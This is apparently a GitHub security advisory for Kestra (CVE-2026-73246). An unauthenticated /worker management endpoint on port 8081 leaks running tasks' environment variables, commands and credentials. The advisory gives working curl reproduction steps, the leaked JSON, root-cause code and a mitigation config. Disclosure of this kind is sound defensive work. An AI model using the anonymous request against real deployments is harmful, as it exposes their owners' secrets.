---
id: "ghsa-m65f-q5gj-hg46"
title: "GHSA-m65f-q5gj-hg46: Kestra: Unauthenticated management `/worker` endpoint exposes live task configuration and plaintext credentials"
aliases:
  - "GHSA-m65f-q5gj-hg46"
  - "CVE-2026-73246"
order: 79738770
ghsa:
  id: "GHSA-m65f-q5gj-hg46"
  severity: "HIGH"
  published: "2026-12-29T17:33:44Z"
  modified: "2026-12-29T17:33:45Z"
  ecosystems:
    - "Maven"
  packages:
    - "io.kestra:kestra"
  cwes:
    - "CWE-200"
    - "CWE-306"
---

# GHSA-m65f-q5gj-hg46: Kestra: Unauthenticated management \`/worker\` endpoint exposes live task configuration and plaintext credentials

| Field | Value |
| --- | --- |
| Advisory | GHSA-m65f-q5gj-hg46 |
| Aliases | CVE-2026-73246 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` |
| Weaknesses | [CWE-200](https://cwe.mitre.org/data/definitions/200.html), [CWE-306](https://cwe.mitre.org/data/definitions/306.html) |
| Published | 2026-12-29T17:33:44Z |
| Modified | 2026-12-29T17:33:45Z |
| Reviewed by GitHub | 2026-12-29T17:33:44Z |
| Published by NVD | 2026-08-11T22:19:05Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| Maven | `io.kestra:kestra` | introduced 2.1.0-rc1, fixed 2.1.3 |  |
| Maven | `io.kestra:kestra` | introduced 2.0.0-rc1, fixed 2.0.18 |  |
| Maven | `io.kestra:kestra` | introduced 0, fixed 1.3.51 | \<= 1.3.50 |

## Details

#### Summary

Kestra's management endpoint on port 8081 exposes the complete configuration of every currently running task through unauthenticated `GET /worker`.

This remains unauthenticated when Kestra OSS Basic Auth (`kestra.server.basic-auth`) is enabled and correctly protects the main API on port 8080. The returned `Task` object can include commands, environment variables, HTTP headers, connection details, and literal credentials.

I reproduced this on the latest release, `v1.3.26`, using the official Docker image. In the test below, an anonymous request recovered the plaintext marker `SAMPLE-TASK-SECRET-91c04d` from a running script task's `env` configuration.

Suggested severity: **High**, CVSS 3.1 **7.5** (`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`).

**The fix was initially planned for 2.0.0 but it has only been available since 2.0.18 and 2.1.3 **

#### Affected version

Confirmed on:

- `kestra/kestra:v1.3.26`

Earlier versions may also be affected, but I have not assigned an unverified lower bound.

#### Preconditions

- The attacker can reach the management listener (8081 by default).
- At least one worker task is running.
- No separate `endpoints.all.basic-auth` credential has been configured.

The main Kestra API may be fully protected by `kestra.server.basic-auth`; no Kestra account is required for this issue.

#### Reproduction

##### 1. Enable Kestra OSS Basic Auth

Start `kestra/kestra:v1.3.26` in standalone mode with the normal repository/storage/queue configuration and:

```yaml
kestra:
  server:
    basic-auth:
      username: admin@example.com
      password: Validation123!
```

Keep the default management endpoint settings. Publish ports 8080 and 8081 as shown in the repository's Docker Compose example.

Confirm the boundary:

```bash
curl -i http://localhost:8080/api/v1/main/flows/example
# HTTP/1.1 401 Unauthorized

curl -i http://localhost:8081/worker
# HTTP/1.1 200 OK
```

##### 2. Create a long-running task as an authenticated administrator

```yaml
id: worker_endpoint_disclosure
namespace: security.validation

tasks:
  - id: long_running_with_secret
    type: io.kestra.plugin.scripts.shell.Commands
    taskRunner:
      type: io.kestra.plugin.core.runner.Process
    env:
      DEMO_API_TOKEN: SAMPLE-TASK-SECRET-91c04d
    commands:
      - sleep 120
```

Create and execute the flow using authenticated requests to port 8080.

##### 3. Read the task anonymously

While the task is running:

```bash
curl -s http://localhost:8081/worker
```

The JSON response contains the full `Task` object, including:

```json
{
  "env": {
    "DEMO_API_TOKEN": "SAMPLE-TASK-SECRET-91c04d"
  },
  "commands": ["sleep 120"],
  "taskRunner": {
    "type": "io.kestra.plugin.core.runner.Process"
  }
}
```

The response also exposes execution/task-run identifiers and other live task metadata.

#### Root cause

The default application configuration enables all management endpoints on port 8081 and marks them non-sensitive:

```yaml
endpoints:
  all:
    port: 8081
    enabled: true
    sensitive: false
```

`WorkerEndpoint` is also explicitly declared non-sensitive:

```java
@Endpoint(id = "worker", defaultSensitive = false)
```

Its response directly serializes the live domain objects:

```java
new WorkerEndpointWorkerTask(
    workerTask.getType(),
    workerTask instanceof WorkerTask wt ? wt.getTaskRun() : null,
    workerTask instanceof WorkerTask wt ? wt.getTask() : null,
    workerTask instanceof WorkerTrigger wt ? wt.getTrigger() : null
)
```

The main `kestra.server.basic-auth` filter does not protect the separate management listener. A second, independent `endpoints.all.basic-auth` setting is required.

The repository's Docker Compose example publishes `8081:8081`, making the insecure default reachable on host interfaces unless the operator adds another network control.

#### Impact

An unauthenticated party with network access to port 8081 can monitor live executions and obtain task configuration belonging to authenticated users.

Depending on the running plugin, disclosed data can include:

- literal API tokens, passwords, and environment variables;
- HTTP authorization headers and target URLs;
- shell commands and script contents;
- database or cloud connection configuration;
- internal execution, task-run, namespace, and flow identifiers.

This report does not claim direct RCE from `/worker`. Integrity impact would depend on how a disclosed credential can be used, so the proposed base score is limited to confidentiality impact.

#### Mitigation confirmed

Configuring independent management authentication changes anonymous `/worker` from 200 to 401:

```yaml
endpoints:
  all:
    basic-auth:
      username: management
      password: a-strong-independent-password
```

This is an available mitigation, but it is not enabled by default and is independent of the main Kestra Basic Auth setting.

#### Suggested fix

1. Replace the `/worker` response with a minimal status DTO. Do not serialize `Task`, `AbstractTrigger`, environment variables, commands, headers, credentials, or arbitrary plugin properties.
2. Change `WorkerEndpoint` to `defaultSensitive = true`.
3. Make management endpoints authenticated/sensitive by default, with narrowly scoped exceptions such as a minimal health probe.
4. Stop publishing port 8081 by default in Docker Compose, or bind it to loopback only.
5. Document prominently that `kestra.server.basic-auth` does not protect the management listener.

## References

- WEB: <https://github.com/kestra-io/kestra/security/advisories/GHSA-m65f-q5gj-hg46>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-73246>
- PACKAGE: <https://github.com/kestra-io/kestra>
